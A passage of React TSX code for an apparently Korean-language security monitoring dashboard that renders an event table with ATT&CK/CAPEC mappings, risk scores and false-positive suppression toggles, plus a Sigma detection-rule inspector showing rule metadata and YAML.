                  <th className="py-2.5 px-3 whitespace-nowrap">장비군 · 시각</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">자산 · IP</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">ATT&amp;CK · CAPEC</th>
                  <th className="py-2.5 px-3 min-w-[240px]">원시 로그 &amp; 분석 근거</th>
                  <th className="py-2.5 px-3 text-right whitespace-nowrap">위험 점수</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-200 dark:divide-slate-800 text-xs">
                {filteredEvents.map((evt) => {
                  const tactic = ATTACK_TACTICS.find((t) => t.id === evt.tacticId);
                  return (
                    <tr
                      key={evt.id}
                      className={`align-top ${
                        evt.suppressedAsNoise
                          ? 'bg-slate-50/60 dark:bg-slate-900/40 opacity-75'
                          : 'hover:bg-slate-50 dark:hover:bg-slate-800/30'
                      }`}
                    >
                      <td className="py-3 px-3 whitespace-nowrap text-xs max-w-[220px]">
                        <div className="font-semibold text-slate-900 dark:text-slate-100">
                          {evt.deviceCategory}
                        </div>
                        <div className="font-mono text-slate-600 dark:text-slate-400">
                          {evt.sourceType} · {evt.timestamp.slice(5, 19).replace('T', ' ')}
                        </div>
                        {evt.deviceVendor && (
                          <div className="font-mono text-xs text-blue-700 dark:text-blue-400 truncate">
                            {evt.deviceVendor}
                          </div>
                        )}
                      </td>
                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-medium text-slate-900 dark:text-slate-100">
                          {evt.targetAssetName ?? evt.assetId}
                        </div>
                        <div className="font-mono text-xs text-slate-500 dark:text-slate-400">
                          {displaySrcIp(evt.sourceIp)}
                        </div>
                      </td>
                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-mono font-semibold text-blue-700 dark:text-blue-400">
                          {evt.attackId || 'BENIGN'} · {evt.capecId || '-'}
                        </div>
                        <div className="text-xs text-slate-500 dark:text-slate-400">
                          {tactic?.nameKo ?? (evt.tacticId || '정상')} · {evt.cweId || '-'}
                        </div>
                      </td>
                      <td className="py-3 px-3 space-y-1">
                        <div className="font-mono text-xs text-slate-700 dark:text-slate-300 break-all bg-slate-100 dark:bg-slate-800/80 px-2 py-1 rounded">
                          {evt.rawLog}
                        </div>
                        <div className="text-xs text-slate-600 dark:text-slate-400">
                          {evt.reasoningKo} ({evt.matchedBy} · {evt.confidence}%)
                        </div>
                        {evt.suppressedAsNoise && (
                          <div className="inline-flex items-center gap-1 text-xs text-emerald-700 dark:text-emerald-400 font-medium">
                            <ShieldCheck className="w-3.5 h-3.5" />
                            <span>오탐 억제: {evt.suppressionReason}</span>
                          </div>
                        )}
                      </td>
                      <td className="py-3 px-3 text-right whitespace-nowrap font-mono tabular-nums">
                        <div
                          className={`text-sm font-semibold ${
                            evt.suppressedAsNoise
                              ? 'text-slate-500 dark:text-slate-400'
                              : evt.assetRiskScore >= 12
                              ? 'text-red-700 dark:text-red-400'
                              : 'text-amber-700 dark:text-amber-400'
                          }`}
                        >
                          {evt.assetRiskScore.toFixed(1)}
                        </div>
                        <div className="text-xs text-slate-500 dark:text-slate-400">
                          {evt.suppressedAsNoise ? '억제됨' : `${evt.confidence}% 신뢰`}
                        </div>
                        {onToggleSuppress && (
                          <button
                            type="button"
                            onClick={() => onToggleSuppress(evt.id)}
                            className={`mt-1.5 rounded border px-2 py-1 text-xs font-semibold transition-colors ${
                              evt.suppressedAsNoise
                                ? 'border-slate-300 text-slate-500 hover:bg-slate-100 dark:border-slate-600 dark:text-slate-300 dark:hover:bg-slate-800'
                                : 'border-red-200 text-red-600 hover:bg-red-50 dark:border-red-800 dark:text-red-400 dark:hover:bg-red-950/30'
                            }`}
                          >
                            {evt.suppressedAsNoise ? '억제 해제' : '오탐 억제'}
                          </button>
                        )}
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        </div>

        {/* Sigma Rule Inspector (11 heterogeneous rules) */}
        <div className="xl:col-span-4 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-4 space-y-3">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-2">
              <Terminal className="w-4 h-4 text-slate-600 dark:text-slate-300" />
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                이기종 Sigma 룰 카탈로그
              </h3>
            </div>
            <span className="font-mono text-xs text-slate-500 dark:text-slate-400">
              {SIGMA_RULES.length}개 활성
            </span>
          </div>

          <div className="flex flex-wrap gap-1.5">
            {SIGMA_RULES.map((rule) => (
              <button
                key={rule.id}
                type="button"
                onClick={() => setSelectedSigmaId(rule.id)}
                className={`px-2 py-1 font-mono text-xs rounded border transition-colors ${
                  selectedSigma.id === rule.id
                    ? 'bg-slate-900 dark:bg-blue-600 text-white border-slate-900 dark:border-blue-600'
                    : 'bg-slate-50 dark:bg-slate-800 text-slate-700 dark:text-slate-300 border-slate-200 dark:border-slate-700'
                }`}
              >
                {rule.id}
              </button>
            ))}
          </div>

          <div className="space-y-1.5 pt-1">
            <div className="text-xs font-medium text-slate-900 dark:text-slate-100">
              {selectedSigma.title}
            </div>
            <div className="text-xs text-slate-600 dark:text-slate-400">
              {selectedSigma.deviceCategory} · {selectedSigma.sourceType} · {selectedSigma.attackId} · {selectedSigma.capecId}
            </div>
            {/* [F10] Sigma 규칙 출처 메타데이터 — 매칭 화면에 저작자·라이선스·원본 저장소 표시 */}
            <div className="text-xs text-slate-500 dark:text-slate-400">
              저작자 {selectedSigma.author} · 라이선스 {selectedSigma.license} ·{' '}
              <a
                href={selectedSigma.source}
                target="_blank"
                rel="noreferrer noopener"
                className="underline decoration-dotted underline-offset-2 hover:text-blue-600 dark:hover:text-blue-400"
              >
                원본 저장소
              </a>
            </div>
            <pre className="p-3 rounded-lg bg-slate-950 text-slate-100 font-mono text-xs leading-relaxed overflow-x-auto">
              {selectedSigma.yamlSnippet}
            </pre>
          </div>
        </div>
      </div>
    </div>
  );
};
